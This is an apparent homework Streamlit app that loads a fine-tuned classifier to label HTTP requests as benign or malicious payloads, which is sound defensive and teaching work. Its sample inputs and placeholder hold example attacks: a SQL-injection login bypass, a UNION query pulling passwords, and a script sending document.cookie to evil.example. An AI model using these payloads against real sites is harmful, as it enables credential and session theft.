"""
ISOM5160 Homework 3 - Streamlit Web-Attack Detection Application (v2).

Loads the fine-tuned classifier from Hugging Face Hub on CPU, applies dual-view
URL decoding and head+tail token truncation matching training preprocessing,
and classifies HTTP requests or logs using the calibrated probability threshold.
"""

from __future__ import annotations

import json
import os
from typing import Any
from urllib.parse import unquote

import streamlit as st
import torch
import torch.nn.functional as F
from huggingface_hub import hf_hub_download
from transformers import (
    AutoModelForSequenceClassification,
    AutoTokenizer,
    PreTrainedModel,
    PreTrainedTokenizerBase,
)

PATCH_VERSION: str = "Patch v2.0 - Streamlit Web-Attack Classifier"
STUDENT_ID: str = "YOUR_STUDENT_ID"  # <-- REPLACE THIS
HF_MODEL_ID: str = "YOUR_HF_USERNAME/YOUR_MODEL_REPO"  # <-- REPLACE THIS

MAX_INPUT_CHARS: int = 4000
MAX_SEQ_LENGTH: int = 256
HEAD_TOKENS: int = 128
TAIL_TOKENS: int = 126
DEFAULT_THRESHOLD: float = 0.63  # Fallback matches ModernBERT-large tuned threshold

SAMPLE_INPUTS: list[str] = [
    "GET /products/search?category=electronics&page=2 HTTP/1.1",
    "GET /login.php?user=admin%27%20OR%201%3D1--&pass=1234 HTTP/1.1",
    "POST /api/v1/profile HTTP/1.1 | body: <script>fetch('http://evil.example/?c='+document.cookie)</script>",
]


def get_hf_token() -> str | None:
    """Retrieve Hugging Face token from Streamlit secrets or environment variables.

    Returns
    -------
    str | None
        Hugging Face access token if configured, else None.
    """
    try:
        return st.secrets.get("HF_TOKEN")
    except Exception:
        return os.environ.get("HF_TOKEN")


@st.cache_resource
def load_model_bundle(
    model_id: str,
) -> tuple[PreTrainedTokenizerBase, PreTrainedModel, float]:
    """Load fine-tuned tokenizer, CPU model, and calibrated decision threshold from Hub.

    Parameters
    ----------
    model_id : str
        Hugging Face Hub repository ID containing the fine-tuned checkpoint.

    Returns
    -------
    tuple[PreTrainedTokenizerBase, PreTrainedModel, float]
        Loaded tokenizer, eval-mode CPU model, and optimal probability threshold.
    """
    hf_token = get_hf_token()
    tokenizer = AutoTokenizer.from_pretrained(model_id, token=hf_token)
    model = AutoModelForSequenceClassification.from_pretrained(
        model_id,
        token=hf_token,
        low_cpu_mem_usage=False,
    )
    model.to(torch.device("cpu"))
    model.eval()

    threshold = DEFAULT_THRESHOLD
    try:
        meta_file = hf_hub_download(
            repo_id=model_id,
            filename="inference_metadata.json",
            token=hf_token,
        )
        with open(meta_file, "r", encoding="utf-8") as f:
            meta = json.load(f)
            threshold = float(meta.get("best_threshold", DEFAULT_THRESHOLD))
    except Exception:
        threshold = DEFAULT_THRESHOLD

    return tokenizer, model, threshold


def enrich_request_text(raw_text: str) -> str:
    """Apply dual-view URL decoding identical to training preprocessing.

    Parameters
    ----------
    raw_text : str
        Raw HTTP request, query string, URL path, or log entry.

    Returns
    -------
    str
        Formatted dual-view string.
    """
    cleaned = raw_text.strip()
    decoded = unquote(unquote(cleaned))
    if decoded != cleaned:
        return f"RAW: {cleaned} | DECODED: {decoded}"
    return f"RAW: {cleaned}"


def classify_request(
    text: str,
    tokenizer: PreTrainedTokenizerBase,
    model: PreTrainedModel,
    threshold: float,
) -> dict[str, Any]:
    """Classify a single request string using head+tail truncation and calibrated threshold.

    Parameters
    ----------
    text : str
        User-provided request or log line.
    tokenizer : PreTrainedTokenizerBase
        Loaded Hugging Face tokenizer.
    model : PreTrainedModel
        Loaded CPU sequence-classification model.
    threshold : float
        Calibrated probability threshold for Payload classification.

    Returns
    -------
    dict[str, Any]
        Dictionary containing 'label', 'confidence_pct', 'payload_prob_pct', and 'was_truncated'.
    """
    cleaned = text.strip()
    was_truncated = len(cleaned) > MAX_INPUT_CHARS
    bounded_text = cleaned[:MAX_INPUT_CHARS]
    enriched_text = enrich_request_text(bounded_text)

    encoded = tokenizer(enriched_text, truncation=False, add_special_tokens=True)
    ids: list[int] = encoded["input_ids"]
    if len(ids) > MAX_SEQ_LENGTH:
        ids = ids[:HEAD_TOKENS] + ids[-TAIL_TOKENS:]

    input_tensor = torch.tensor([ids], dtype=torch.long, device="cpu")
    attention_mask = torch.ones_like(input_tensor, device="cpu")

    with torch.no_grad():
        logits = model(input_ids=input_tensor, attention_mask=attention_mask).logits
        probs = F.softmax(logits, dim=-1)[0]

    benign_prob = float(probs[0].item())
    payload_prob = float(probs[1].item())

    if payload_prob >= threshold:
        pred_label = "Payload"
        confidence_pct = payload_prob * 100.0
    else:
        pred_label = "Benign"
        confidence_pct = benign_prob * 100.0

    return {
        "label": pred_label,
        "confidence_pct": confidence_pct,
        "payload_prob_pct": payload_prob * 100.0,
        "was_truncated": was_truncated,
    }


def main() -> None:
    """Render the Streamlit user interface and handle classification requests."""
    print(PATCH_VERSION)
    st.set_page_config(page_title="Web-Attack Detection Classifier", layout="centered")

    st.title("Web-Attack Request & Log Classifier")
    st.markdown(f"**Student ID:** `{STUDENT_ID}` | **Model:** `{HF_MODEL_ID}`")
    st.warning(
        "Notice: This application is a teaching prototype for coursework demonstration only "
        "and is not a production security control."
    )

    sample_choice = st.selectbox(
        "Optional: Load an example HTTP request or payload",
        options=["-- Enter custom text below --"] + SAMPLE_INPUTS,
    )
    default_text = "" if sample_choice.startswith("--") else sample_choice

    user_input = st.text_area(
        "Paste HTTP request line, URL path, query string, or log entry:",
        value=default_text,
        height=140,
        placeholder="e.g., GET /index.php?id=1 UNION SELECT username, password FROM users--",
    )

    if st.button("Classify Request", type="primary"):
        if not user_input or not user_input.strip():
            st.error("Input is empty. Please enter a request line, URL, or log entry.")
            return

        try:
            with st.spinner("Loading fine-tuned model and analyzing request..."):
                tokenizer, model, threshold = load_model_bundle(HF_MODEL_ID)
                result = classify_request(user_input, tokenizer, model, threshold)
        except Exception as exc:
            st.error(f"Model inference failed: {exc}")
            return

        if result["was_truncated"]:
            st.info(
                f"Input exceeded {MAX_INPUT_CHARS} characters and was bounded before tokenization."
            )

        st.subheader("Classification Result")
        col1, col2 = st.columns(2)
        col1.metric("Predicted Class", result["label"])
        col2.metric("Confidence", f"{result['confidence_pct']:.2f}%")

        if result["label"] == "Payload":
            st.error(
                f"Alert: Classified as malicious **Payload** ({result['confidence_pct']:.2f}% confidence). "
                "Flag for security analyst review."
            )
        else:
            st.success(
                f"Clear: Classified as **Benign** traffic ({result['confidence_pct']:.2f}% confidence)."
            )


if __name__ == "__main__":
    main()
